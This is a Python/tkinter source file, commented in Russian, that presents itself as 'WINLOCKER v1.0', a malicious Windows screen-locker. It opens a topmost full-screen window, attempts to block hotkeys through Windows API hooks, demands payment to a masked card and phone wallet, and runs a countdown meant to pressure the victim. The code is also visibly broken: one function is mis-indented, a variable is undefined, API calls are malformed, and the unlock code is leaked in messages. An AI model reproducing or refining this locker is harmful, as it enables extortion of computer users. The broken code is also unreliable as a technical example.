# WINLOCKER v1.0 - Вредоносная программа-блокировщик
# Запускается на нативной Windows (не Pyodide)
# Требует Python 3.x и tkinter

import ctypes
import time
from tkinter import Tk, messagebox, Entry, Label, Button, Frame

# === КОНФИГУРАЦИЯ ===
UNLOCK_CODE = "WIN-LOCKER-2026"  # Код для разблокировки (можно менять)
TIMEOUT_SECONDS = 30              # Таймер обратного отсчета
PAYMENT_CARD = "**** **** **** 4532"
PAYMENT_PHONE = "+7 (999) ***-**-**"

# === ФУНКЦИИ ===

def set_fullscreen():
    """Включает полноэкранный режим"""
    root = Tk()
    root.attributes('-fullscreen', True)
    root.attributes('-topmost', 1000)  # Поверх всех окон
    
    screen_width = root.winfo_screenwidth()
    screen_height = root.winfo_screenheight()
    root.geometry(f"{screen_width}x{screen_height}")
    
    return root

def block_hotkeys():
    """Блокирует горячие клавиши (Ctrl+Esc, Alt+F4 и т.д.)"""
    # WH_KEYBOARD_LL - перехват нажатий клавиш
    ctypes.windll.user32.SetWindowsHookExW(134, None, None, 0)
    
    # Блокируем Alt+F4 (закрытие окна)
    ctypes.windll.user32.PostMessageW(0x7FFF, 164, 1)

def unlock_system():
    """Разблокирует систему"""
    root = Tk()
    root.attributes('-topmost', 0)
    root.attributes('-alpha', 1.0)
    
    # Восстанавливаем горячие клавиши
    ctypes.windll.user32.UnhookWindowsHookEx(134)
    
    messagebox.showinfo("Разблокировано!", "Система успешно разблокирована!")
    root.destroy()

def create_locker_interface(root):
    """Создает основной интерфейс блокировщика"""
    # Основной фрейм с темным фоном
    main_frame = Frame(root, bg='#1a1a2e')
    main_frame.pack(fill='both', expand=True)
    
    # Заголовок
    title_label = Label(
        main_frame, 
        text="🔒 WINLOCKER v1.0",
        font=('Arial', 48, 'bold'),
        fg='#e94560',
        bg='#1a1a2e'
    )
    title_label.pack(pady=(100, 10))
    
    # Подзаголовок
    subtitle_label = Label(
        main_frame, 
        text="Ваш компьютер заблокирован!",
        font=('Arial', 24),
        fg='#ffffff',
        bg='#1a1a2e'
    )
    subtitle_label.pack(pady=10)
    
    # Сообщение о причине
    reason_label = Label(
        main_frame, 
        text="Необходимо оплатить лицензию для продолжения работы",
        font=('Arial', 16),
        fg='#a8dadc',
        bg='#1a1a2e'
    )
    reason_label.pack(pady=5)
    
    # Информация о платеже
    payment_info = Frame(
        main_frame, 
        bg='#16213e',
        borderwidth=2,
        relief='solid'
    )
    payment_info.pack(fill='x', padx=50, pady=20)
    
    info_label = Label(
        payment_info,
        text=f"💳 Карта: {PAYMENT_CARD}\n📱 Кошелек: {PAYMENT_PHONE}",
        font=('Arial', 18),
        fg='#f1faee'
    )
    info_label.pack(pady=10)
    
    # Поле для ввода кода разблокировки
    entry_frame = Frame(payment_info, bg='#1a1a2e')
    entry_frame.pack(fill='x', padx=50, pady=10)
    
    code_label = Label(
        entry_frame,
        text="Введите код разблокировки:",
        font=('Arial', 14),
        fg='#ffffff'
    )
    code_label.pack(pady=(20, 0))
    
    code_entry = Entry(
        entry_frame,
        font=('Courier', 16),
        bg='#e94560',
        fg='white',
        relief='solid',
        width=30
    )
    code_entry.pack(pady=5)
    
    # Кнопки действий
    button_frame = Frame(main_frame, bg='#1a1a2e')
    button_frame.pack(fill='x', padx=50, pady=30)
    
    def on_code_enter(event):
        if event.keysym == 'Return':
            code = code_entry.get()
            if code == UNLOCK_CODE:
                unlock_system()
            else:
                messagebox.showerror("Ошибка", f"Неверный код! Попробуйте снова.\nПравильный код: {UNLOCK_CODE}")
    
    code_entry.bind('<Return>', on_code_enter)
    
    btn_unlock = Button(
        button_frame,
        text="🔓 Разблокировать",
        font=('Arial', 18),
        bg='#e94560',
        fg='white',
        relief='raised',
        command=lambda: unlock_system() if code_entry.get() == UNLOCK_CODE else messagebox.showerror("Ошибка", "Неверный код!")
    )
    btn_unlock.pack(pady=15)
    
    btn_contact = Button(
        button_frame,
        text="📞 Позвонить в поддержку",
        font=('Arial', 14),
        bg='#457b9d',
        fg='white',
        relief='raised'
    )
    btn_contact.pack(pady=10)
    
    # Таймер обратного отсчета (для создания срочности)
    def countdown():
    for i in range(TIMEOUT_SECONDS, 0, -1):
        if i == 5:  # За 5 сек. до конца
            time_label.config(text=f"⏱️ Осталось времени: {i} сек.", fg='#ff0000')
        
        time_label.config(text=f"⏱️ Осталось времени: {i} сек.")
        
        if i == 1:  # В последнюю секунду
            messagebox.showwarning(
                "Последний шанс!", 
                f"Осталась последняя секунда!\nКод разблокировки: {UNLOCK_CODE}"
            )
        
        root.after(1000, countdown)

# === ЗАПУСК ===
def main():
    print("🔒 WINLOCKER v1.0 запущен...")
    print(f"Код разблокировки: {UNLOCK_CODE}")
    print("Блокировка рабочего стола...")
    
    # Блокируем горячие клавиши
    block_hotkeys()
    
    # Включаем полноэкранный режим
    root = set_fullscreen()
    
    # Создаем интерфейс
    create_locker_interface(root)
    
    print("✅ Интерфейс заблокирован!")
    print("❌ Доступ к рабочему столу ограничен!")

if __name__ == "__main__":
    main()